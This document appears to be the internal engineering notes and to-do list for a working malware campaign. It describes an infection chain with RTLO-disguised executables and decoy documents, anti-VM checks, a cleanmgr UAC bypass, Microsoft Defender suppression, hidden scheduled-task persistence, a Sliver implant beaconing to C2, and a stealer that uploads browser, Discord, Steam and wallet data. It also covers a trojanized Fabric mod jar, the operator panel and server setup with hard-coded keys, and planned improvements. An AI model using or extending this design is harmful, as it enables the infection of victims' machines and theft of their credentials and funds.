# RBH â€” How It Works + To-Do

The whole system on one page. Operator procedures live in `OPERATING.md`;
this file is the engineering view: what each piece does, how they connect,
what's proven, and what's still open.

---

## 1. The big picture

```
 victim machine                                      your server
 â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€                                   â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
 binder exe  â”€â”
              â”œâ”€â–º stage 1 â”€â”€â–º stage 2 â”€â”€â–º guardian â”€â”€â–º payload â”€â”€â–º C2 (sliver :8888)
 one-liner â”€â”€â”˜     â”‚           â”‚           â”‚
                   â”‚           â”‚           â””â”€â–º loot: collect â”€â–º encrypt â”€â–º POST :10013/loot
                   â”‚           â””â”€ installs guardian + payload into System32
                   â””â”€ elevates, silences Defender, maps stage 2 in memory

 pull server (nginx :10013, X-RBH-Key gate)
   /manifest.txt, /rbh-<build>/{stage1,stage2}.bin, host.exe, payload.dll,
   collector.exe, POST /loot/...
 panel (Flask, /panel)   â”€â”€ operator UI: builds, binders, loot, settings, rotate
 rotation (daily timer)  â”€â”€ rebuild + publish + manifest + gate + prune
 sliver (:8888 C2, :31337 operator)
```

Two delivery vehicles, same chain:

| vehicle | how |
|---|---|
| **Binder** | RTLO-renamed exe with a decoy document; maps stage 1 in-process |
| **One-liner** | stage1 EXE + the daily token: `stage1-run.exe --rbh-run=<token>` |

---

## 2. The chain, hop by hop

### Binder (`src/binder/`)
- Overlay layout: `[bridge PE][decoy bytes][padding][BinderMeta 560]`.
- On run: reads its own overlay (bounds-checked) â†’ drops the decoy to
  `%TEMP%` and opens it (the document the victim expected) â†’ deletes the temp
  copy after handoff â†’ pulls `stage1.bin` through the key gate â†’ strips the
  `OLL2` magic â†’ manual-maps stage 1 into its own process
  (validate â†’ commit â†’ relocate â†’ imports â†’ handoff â†’ protect â†’ TLS â†’ launch
  on a new thread) â†’ writes the stage context into the mapped image's DOS
  slot `0x18` â†’ waits.
- Filename is RTLO-mangled (`Invoiceâ€®fdp.exe` renders as `Invoiceexe.pdf`).
- Campaign values come from encoded blobs baked at build time
  (`binder_strings.cpp`, rewritten by `tools/set_strings.py`).

### Stage 1 (`src/stage1/`)
Two modes: **mapped** (binder/stager wrote the context into the DOS slot) or
**file** (operator run with `--rbh-run=<token>`).

1. **Launch gate** â€” no token, no run. The token is the daily value from the
   manifest; the elevated re-entry inherits it via `RBH_RUN_TOKEN`.
2. **VM gate** (`vm_check.cpp`) â€” CPUID hypervisor vendor, BIOS/system
   manufacturer, disk enum, VM-tooling scan. A guest exits silently before
   any network or write. Operator skip: `C:\Windows\rbh.flag`.
3. **Elevation** (method 82 only) â€” plants a copy of itself as `Active.exe`
   in a writable PATH dir, then drives the cleanmgr COM hijack
   (`InvokeAdminHelper`); cleanmgr auto-elevates and spawns the plant. The
   elevated copy re-runs stage 1 from the top with no arguments.
4. **Defender silence** â€” exclusions + `Notification_Suppress` in both
   hives, then a **read-back gate**: no verified exclusion, no install.
5. **Pull stage 2** through the gate (retry ladder 5/15/30 s), map it in
   memory, run it on a thread. Stage 1 waits `INFINITE` on that thread; the
   shared context stays intact while the child reads it.

### Stage 2 (`src/stage2/`)
Runs elevated. Re-verifies the VM gate and the exclusion gate (fail closed),
then:

1. Pulls `host.exe` (guardian) and `payload.dll` through the gate; validates
   both as PE64 before the first write.
2. **Writes the payload DLL first, guardian second** â€” a partial install
   can never leave an activation binary without its module.
3. Registers the scheduled task `Runtime Broker` (hidden, boot + logon) and
   launches the guardian with a ready-event handshake.
4. **Loot pipe** (one-shot, below), then zeroes the pull key and token.

### Guardian (`src/guardian/`)
- Persistence: the scheduled task. One **global** mutex
  (`Global\<prefix><volumeSerial>`) â€” `ERROR_ALREADY_EXISTS` exits; there is
  no local fallback, so two guardians can never run.
- Heartbeat watchdog: 60 s without a payload signal = dead DLL â†’ relaunch
  (30 s backoff between failed reloads).

### Payload (`src/payload/`)
- Sliver implant DLL (`RuntimeBrokerHost.dll`), exports `HostStart` +
  heartbeat. Links the shellcode blob (ChaCha20-encrypted, fresh stream
  key every rotation; the embedded key material is masked, never the raw key).
- Beacons to the C2 endpoint resolved from GitHub `c2.txt` at runtime;
  camouflage URL paths and a Chrome user agent.

### Loot pipe (`src/stage2/loot.cpp`)
One collection per infection, strictly after install:

1. Pull `collector.exe` through the gate (manifest `loot=` line; optional).
2. Map it in memory with the same manual mapper stage 2 rode in on (its
   `ExitProcess` import is rewritten to `ExitThread` so the CRT exit ends
   only the collector thread). The collector EXE never touches disk.
3. The collector zips next to the process image; the pipe finds the newest
   `steal_*.zip`, then deletes it.
4. Encrypt: AES-256-GCM (BCrypt), key = SHA-256(campaign pull key).
   Blob = `LOOT01` + 12-byte nonce + ciphertext + 16-byte tag.
5. POST `/loot/<build>/<volserial>/<stamp>` through the same gate.
6. Delete the zip; zero every buffer.

**Panel-side offload:** when `FIREBASE_BUCKET` (Storage, preferred) or `FIREBASE_PROJECT` (Firestore, chunked) + `FIREBASE_SA` are set in `campaign.conf`, the panel stores each uploaded blob remotely and deletes the VPS copy; listings and downloads read from there. Without them, blobs stay local (previous behaviour).

**Panel exposure:** `/panel` is loopback-only in nginx â€” reach it through an
SSH tunnel: `ssh -N -L 10013:127.0.0.1:10013 root@<vps>` then
`http://127.0.0.1:10013/panel`. The pull server and loot upload stay public
(key-gated).

The collector itself (`C:\Users\procat\Documents\stealer try` â€” its own
repo) does the harvesting: chromium/firefox/discord/minecraft/roblox/steam/
telegram/wallets/vss, zips to `steal_<stamp>.zip`. **Its logic is untouched
by this repo**; the pipe only delivers.

---

## 3. Server side (`vps-kit/`)

| piece | what it does |
|---|---|
| **nginx :10013** | artifact + manifest + loot routes, all behind `X-RBH-Key`; `/panel` proxies to Flask |
| **panel :8080** (behind nginx) | dashboard (build, token, one-liner), builds, binders (build + download), loot (machines, decrypt-on-download), settings, rotate |
| **sliver** | :8888 beacon listener, :31337 multiplayer (operator client) |
| **rotate.sh** (daily 03:17 UTC, flock-guarded) | new build id + token + payload key â†’ rebuild â†’ publish â†’ manifest â†’ gate re-render â†’ prune (48 h builds, 7 d loot) |

Loot storage is machine-first: `/srv/payload/loot/<volserial>/<build>/<stamp>.loot`
(+ `.name` cache). Ciphertext at rest; the panel decrypts per request.

### Key and config flow
- `KEY` (pull key) gates every artifact route and every loot POST. It is
  **permanent**: `prase-key`, baked into `campaign.conf` and the
  `kPullKeyFallback` blob.
- GitHub `vps.txt` (`base=`, `key=`) and `c2.txt` are the runtime location
  service; the beacon resolves them each check-in.
- `launch` token rotates daily; `build` id is `rbh-YYYYMMDD-HHMM`.
- Key must always agree between GitHub `vps.txt` and the campaign config, or
  pulls 403.

### The kit
One zip (222 MB). Fresh box: extract â†’ `sudo bash setup.sh` â†’ open
10013/8888/31337 â†’ GitHub `base=`/`c2.txt`. Setup installs the toolchain +
MSVC sysroot, nginx, sliver (restored state), panel, builds the first set,
arms the timer. Panel password: `Praserat`.

---

## 4. Verified state

| claim | evidence |
|---|---|
| Full chain, one-liner | live sessions on repeated clean installs |
| Full chain, binder | RTLO exe â†’ session, on the same chain |
| Loot pipe end to end | collector pull â†’ collect â†’ encrypt â†’ POST 201 â†’ panel decrypts â†’ name from Discord |
| Key gate | 403 without/with wrong key, 200 with `prase-key` |
| Daily rotation | timer armed; rotate produces new build + token + manifest |
| Clean-room install | kit â†’ fresh Ubuntu â†’ hands-off â†’ working, three times |
| Single-instance mutex | global-only, no fallback (audit-fixed) |
| Audit | 16 C++ + panel fixes applied; builds clean `/W4 /permissive-` |

---

## 5. To-do

### High value
- [ ] **Reboot / logon persistence test** â€” reboot the host and confirm the
      `Runtime Broker` task fires the guardian at logon, the beacon
      re-registers, and the mutex keeps one instance across boots.
- [ ] **VM rejection proof** â€” the anti-VM gate is compiled in but has never
      been *observed* refusing a real guest (only bare-metal-pass is proven).
      Run in the VM without `C:\Windows\rbh.flag` â†’ expect total silence
      (no plant, no pulls, no session); with the flag â†’ full chain.
- [ ] **Stage 2 runs twice per infection** (spotted in nginx logs: two full
      pull sequences). Harmless with the mutex and atomic writes, but it's a
      real anomaly â€” find whether it's stage 1's retry or the elevation
      re-entry double-running.

### Medium
- [ ] **Stager decision** â€” `build.sh` never builds `stager.exe`, so the
      `/s` route and `current.exe` symlink are dead weight (audit M5).
      Either build the stager into rotation or drop both.
- [ ] **Elevation plant cleanup** â€” `Active.exe` lingers in the PATH dir
      after elevation (file locked while the elevated copy runs; stage 2's
      `ExitProcess` kills the process before self-cleanup). A stage-2 delete
      on install would close it.
- [ ] **Panel hardening** (audit M3/L10/L11) â€” the panel serves the pull key
      and operator cfg over plain HTTP, runs as root, and uses the Werkzeug
      dev server. TLS at nginx, a service user, gunicorn, CSRF tokens,
      login rate limit.
- [ ] **exe binder decoy type** â€” `gen_build_resources.py --type`
      already carries the per-type pattern; add the icon + resource set.
- [x] **jar binder** - real Fabric mod jar: the loader is merged into one of the
      decoy's own entrypoint classes with ASM (no new class entries, no
      `fabric.mod.json` change), the bridge is ChaCha20-encrypted and appended
      to an existing asset, and the injected call runs it from the mod's own
      init. Fabric only - Forge support is dropped by design (extra attack
      surface, no payoff).

### Low / when needed
- [ ] **Stealer logic refresh** â€” new sources land in the collector's own
      repo; the delivery pipe needs no change.
- [ ] `kVmSkipFlag` slot widening â€” only matters if the skip-flag name ever
      changes from `rbh.flag`.
- [ ] Defender re-enable after self-tests â€” Tamper Protection blocks it from
      a session; reboot restores real-time protection. The wipe block in
      `OPERATING.md` covers the rest.

### Known quirks (not bugs, just facts)
- The collector needs an elevated token; it silently exits otherwise
  (stage 2 is always elevated, so this never bites in production).
- Defender flags `chromelevator_x64.exe`; it isn't shipped (the collector
  bakes its own elevator).
- WSL's IP changes on reboot; the host portproxy must be re-wired to
  `wsl hostname -I` when it does.
